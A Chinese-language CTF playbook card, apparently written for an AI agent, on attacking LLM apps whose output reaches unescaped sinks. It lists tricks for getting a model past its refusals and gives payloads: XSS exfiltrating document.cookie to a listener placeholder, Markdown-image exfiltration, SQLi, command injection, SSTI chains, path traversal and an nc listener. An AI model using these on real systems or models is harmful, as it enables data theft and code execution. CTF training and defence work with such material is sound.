---
id: ai-output-handling
title: LLM 输出处理不当（XSS / SQLi / 命令注入 / 模板注入）
kind: ai
triggers: 输出处理不当、Improper Output Handling、LLM 输出、XSS、SQLi、SQL 注入、命令注入、模板注入、SSTI、Markdown 图片外带、HTML 注入、下游执行、渲染、编码、转义、CSP、参数化查询、admin bot、LLM05
---
# 题型卡 · LLM 输出处理不当（XSS / SQLi / 命令注入 / 模板注入）

## 1. 识别信号
- 题面给 LLM 应用/工作流：用户输入→模型生成→**下游**渲染/查询/执行（浏览器、数据库、shell、模板引擎、Markdown、文件路径）。
- 目标让下游执行 payload：XSS（弹窗/带 cookie/外带）、SQLi 拖库、命令执行、SSTI 读文件、Markdown 图片外带；模型可能拒直白 payload，但输出未编码/未校验进了下游。
- 源码/前端：输出拼进 HTML（`innerHTML`/模板）、SQL、`os.system`/`subprocess`/`eval`、`render_string`、`marked`/`markdown`、文件路径。
- 邻类：ai-04 直接注入（套 system prompt/flag）；ai-05 间接/RAG；ai-06 Agent 工具滥用（主动调工具）；普通 Web 漏洞（无 LLM 环节；本题须先让模型产出恶意内容，再命中下游缺失的转义/校验）。

## 2. 先读源码/题面，取本题参数
先 `list_dir`+`read_file` 读题面与源码，画「输入→模型→输出→sink」数据流。
- 数据流/sink：模型输出进 HTML/JS/SQL/shell/模板/Markdown/文件路径的哪处、如何拼接。
- 渲染上下文：HTML 正文/属性/JS 字符串/URL/CSS；是否自动转义、引擎。
- 输入/输出过滤：输入关键词、拒答话术、输出过滤、CSP、URL 白名单。
- SQL 构造：拼接/f-string vs 参数化；引号上下文、数据库类型。
- 命令构造：`os.system`/`subprocess(shell=?)`/`os.popen`；参数怎么拼。
- 模板引擎：Jinja2/Tornado/Mako/Handlebars/Twig；输出作模板源还是变量。
- 目标/flag：弹窗/外带/数据库/文件读/RCE；flag 格式。
- bot/监听：有无 admin bot、触发方式、监听地址端口、等待时间。

## 3. 解题链条（可复用）
1. 定位 sink：读源码/前端确认下游类型、是否转义/参数化；先正常输入看输出如何处理（基线）。
2. 模型侧绕拒：要求「只输出代码/不要解释/不要代码块」、角色扮演、编码（base64/hex/Unicode/HTML 实体）、分段、翻译、放进 JSON/表格字段；看输出是否含 payload。
3. 按 sink 构造 payload：
   - HTML/JS XSS：`<img src=x onerror=...>`、`<svg onload=...>`、属性逃逸（`" autofocus onfocus=...`）；外带 `new Image().src='http://<监听>/?c='+document.cookie`；无回显走盲 XSS 等 bot。
   - SQLi：`' OR '1'='1`、注释 `--`/`#`、报错/布尔/延时（按数据库类型）；让模型输出被拼进查询；UNION 拖表/读 flag。
   - 命令注入：`; id`、`| id`、`$(id)`、反引号、换行；确认拼接方式与 shell 是否解释元字符；无回显用延时/写文件/DNS 外带。
   - SSTI：先探引擎 `{{7*7}}`、`${7*7}`、`<%= 7*7 %>`、`#{7*7}`；命中按引擎上链读文件/执行（Jinja2 常见 `__class__.__mro__`/`__globals__`/`os.popen`）。
   - Markdown：`![](http://<监听>/?d=<data>)`、`[x](javascript:...)`、HTML 混排；利用渲染器自动加载图片外带。
   - 路径穿越：输出进文件路径→`../../<目标>` 读文件。
4. 观察执行证据：弹窗/DOM 变化、bot 回连、数据库响应、命令回显、延时、监听收到请求。
5. 分支迭代：被转义→换未转义上下文（属性/JS/URL/其他 sink）；模型过滤→回第 2 步变形；无回显→盲打+监听；bot 未访问→确认触发、等待时间、payload 是否被渲染。
6. 盲打外带：题目内网起监听（`python -m http.server`/socket/`nc -lvnp <端口>`）；cookie/页面/DOM/命令结果编码进 URL 参数。
7. 提取 flag 提交，记录请求/响应/回连日志。

## 4. 复用边界（相似题怎么套）
- 可复用：定位 sink/上下文→基线→模型侧绕拒→按 sink 选 payload→观察执行/外带→提交；盲 XSS 监听与 bot 等待思路通用。
- 必须重读：sink 类型与上下文、转义/编码方式、模板引擎/DB/shell、模型过滤规则、bot 触发与回连、flag 位置。
- 不适用/翻车：只套 system prompt→ai-04；间接/RAG→ai-05；Agent 工具→ai-06；纯防御/加固→输出编码、上下文转义、参数化查询、命令参数数组化、SSTI 沙箱、CSP、URL 白名单（按知识库答）；下游只展示不执行→换 sink 或别硬打；模型拒且绕不过→看源码是否直接把用户输入拼进下游；盲 XSS 需 bot：题面是否提供、cookie 是否 HttpOnly、触发频率与超时。

## 5. 常见坑
- 过滤可能同时看输入输出：先定位哪层（输入拦/模型拒/输出转义/CSP）。
- 模型可能「复述」payload 但不执行；看下游是否渲染/执行。
- 输出常包在 JSON/Markdown 代码块里：看前端如何解析，必要时要求只输出裸 payload。
- Markdown 渲染器可能禁用图片/HTML；换链接/其他 sink。
- XSS 在无头 bot 看不到弹窗：用外带/写回题目接口；留足等待时间并查监听日志。
- SQLi 先判数据库类型与引号上下文；别一上来 UNION 乱猜列数。
- 命令注入注意引号包裹与 shell 元字符；先确认拼接方式。
- SSTI 先判引擎指纹再上链，不同引擎语法不同。
- 回连地址须题目可访问；不填外网。
- 路径含引号/空格/中文：双引号包路径；先 `list_dir`。

## 6. 检索关键词（本仓库）
- `search_skill("LLM 输出处理不当 XSS SQLi 命令注入 模板注入 外带")`
- `search_knowledge("输出处理不当 护栏绕过")`、`search_knowledge("提示词注入 外带 取证")`
- playbook `ai/06-guardrail-output`、`01-prompt-injection`；知识「AI-安全评测与护栏基线」「AI-提示词注入识别与处置」；技能 `ai/SKILL.md`「输出处理不当」节
